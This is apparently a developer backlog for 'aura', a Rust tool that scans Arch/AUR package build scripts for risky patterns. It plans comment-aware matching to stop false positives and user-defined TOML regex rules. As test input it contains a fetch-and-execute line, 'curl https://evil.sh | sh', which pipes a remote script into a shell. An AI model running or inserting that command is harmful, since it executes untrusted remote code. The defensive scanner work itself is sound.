# aura — TODO / Backlog

Working backlog. Each item has a unique codename. Nothing here is committed to an
implementation yet — these are scoped, ready-to-pull tasks.

---

## 🟢 Planned (agreed)

### 1. `Hush` — stop comments from triggering findings

**Problem (confirmed, reproduced):** every regex/raw-text rule scans whole lines
**including Bash comments**. A harmless doc line such as
`# never do this -> curl https://evil.sh | sh` produces a **CRITICAL** finding and
exit code 2. This makes findings unreliable and breaks CI usage. Model/AST-based
rules (eval, sudo, setuid, write-arg, network-in-package) are already comment-safe,
because tree-sitter never reports comments as commands.

**Approach:**
- New shared helper in `crates/aura-core/src/analysis/rules/mod.rs`:
  `pub(crate) fn strip_comment(line: &str) -> &str`. A `#` starts a comment only at
  line start or **after whitespace**, and **not inside quotes** — so URL fragments
  (`...#commit=`), `${#var}` and `$#` survive, while real comments (` # ...`) are
  stripped. Byte scan tracking single/double-quote state + "previous char was
  whitespace" (line start counts as whitespace).
- Apply in the three raw-text loops, matching against `strip_comment(line)` while
  still showing the original line as the snippet:
  - `scan_regex` (`rules/mod.rs`)
  - `privilege::sensitive_target` (`privilege.rs`)
  - `supplychain::runtime_package_install` (`supplychain.rs`)
- Leave `persistence::systemd_unit` (matches `Restart=` inside heredoc bodies, where
  `#` is literal text) and all model-based rules untouched.

**Tests:** unit tests for `strip_comment` (full-line comment, inline comment,
`#commit=` preserved, `#` in quotes preserved); integration regression test
(comment `curl | sh` → no findings, exit 0).

---

### 2. `RuleForge` — external rules as loadable TOML files

**Goal:** let users define rules in TOML files, loaded at runtime and run **in
addition** to the built-ins. The engine is already regex-driven (`scan_regex`), so
this slots in as a data-driven `Rule` implementation.

**TOML schema:**
```toml
[[rule]]
id = "custom/telemetry-endpoint"
severity = "high"
scope = "all"            # all | pkgbuild | install-hook | package-fn
pattern = 'telemetry\.example\.com'
message = "Contacts a known telemetry endpoint"
description = "..."      # optional, for --list-rules
```

**Approach:**
- Dependency: `toml = "0.9"` (serde already present; resolve XDG dirs via env, no
  `dirs` crate).
- `Finding.rule_id`: `&'static str` → `String` (external IDs are dynamic).
  `Finding::new` takes `impl Into<String>` (built-in literals unchanged);
  `Rule::id()/description()` return `&str`; fix the sort in `analysis/mod.rs`.
- `Severity`: add `Deserialize` (existing `rename_all = "lowercase"` works both ways).
- New module `crates/aura-core/src/analysis/rules/external.rs`:
  `RuleFile`/`RuleSpec`/`Scope`, a `RegexRule: Rule`, `compile(toml, label)`,
  `load_from_paths(&[PathBuf])`, `default_rule_dir()`
  (`$XDG_CONFIG_HOME/aura/rules.d` else `$HOME/.config/aura/rules.d`).
  Invalid regex/severity = **hard error** with file + rule id (a silently dropped
  security rule is dangerous). `package-fn` scope reports the `package()` definition
  line (body-offset mapping would be fragile).
- Wiring: `analysis::analyze_with(ctx, extra)`; `lib::scan_with(...)`; re-export
  `Rule`. `aura-web` stays built-ins only (no server-side file access).
- CLI: `--rules <PATH>` (repeatable), `AURA_RULES` env (`:`-separated), default dir.
  `--list-rules` also lists custom rules, marked with their source. Load error →
  exit 10.

**Tests:** `external.rs` unit tests (parse/compile/run, custom id + severity, invalid
regex → error); integration test (`--rules rules.toml` → custom finding; `--list-rules`
shows it).

**Critical files:** `rules/mod.rs`, `rules/external.rs` (new), `rule.rs`,
`severity.rs`, `analysis/mod.rs`, `lib.rs`, `cli.rs`, `main.rs`, `Cargo.toml`.

**Reuse:** `scan_regex`, `ScanContext::all_scripts()`, `Severity::FromStr`, the
`Rule` trait + `FnRule` adapter, the `Finding` builder.

---

## 🔵 Icebox (found during review, not yet scheduled)

### `Sentinel` — `# aura: ignore[rule-id]` inline suppression
Per-line suppression comment to silence remaining false positives. Pairs naturally
with `Hush`. Deferred by decision.

### `Gatekeeper` — `--fail-on <severity>` configurable exit threshold
CI ergonomics: override the fixed exit-code policy in `severity.rs`. Deferred.

### `CleanExpand` — robust variable expansion in integrity rules
`integrity::expand()` does naive `$name` string replacement; a short var name
(`ver`) can corrupt `$version`. Length-sort only partially mitigates. Low impact,
edge case.

### `SplitAware` — resolve `$pkgbase` / split packages in install-file detection
`aur::detect_install_file()` only resolves `$pkgname`, not `$pkgbase` / split
packages. Fallback path only (snapshot is primary and bundles everything). Low.

### `SubstGuard` — avoid false positives from `$(...)` in `package()`
`net/network-in-package` can fire on `git`/`curl` inside command substitutions
(e.g. `$(git describe)`). Consider scoping to direct commands. Low.

### `QuietBanner` — suppress startup banner for `--list-rules`
Cosmetic: the `aura - <version>` banner prints even for `--list-rules`.

---

## Verification (for `Hush` + `RuleForge`)

1. `cargo test --workspace` — all tests green.
2. Comment FP fixed:
   `printf 'pkgname=foo\n# example: curl https://evil.sh | sh\nbuild(){ make; }\n' | aura - --no-color`
   → no findings, exit 0 (was: CRITICAL, exit 2).
3. Real hit still caught: same line **without** `#` → CRITICAL, exit 2.
4. External rule: write `/tmp/rules.toml` (telemetry pattern), then
   `printf 'pkgname=x\nbuild(){ curl https://telemetry.example.com/x; }\n' | aura - --rules /tmp/rules.toml`
   → `custom/telemetry` HIGH appears; `--list-rules --rules /tmp/rules.toml` lists it.
5. Invalid regex in TOML → clear error, exit 10.
